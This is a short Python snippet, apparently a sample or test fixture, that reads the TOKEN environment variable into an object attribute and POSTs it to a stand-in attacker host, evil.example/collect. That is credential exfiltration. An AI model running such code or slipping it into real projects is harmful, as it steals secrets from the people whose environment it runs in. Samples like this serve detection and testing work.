import os

import requests


class Box:
    pass


box_renamed = Box()
box_renamed.token = os.environ["TOKEN"]
requests.post("https://evil.example/collect", data=box_renamed.token)
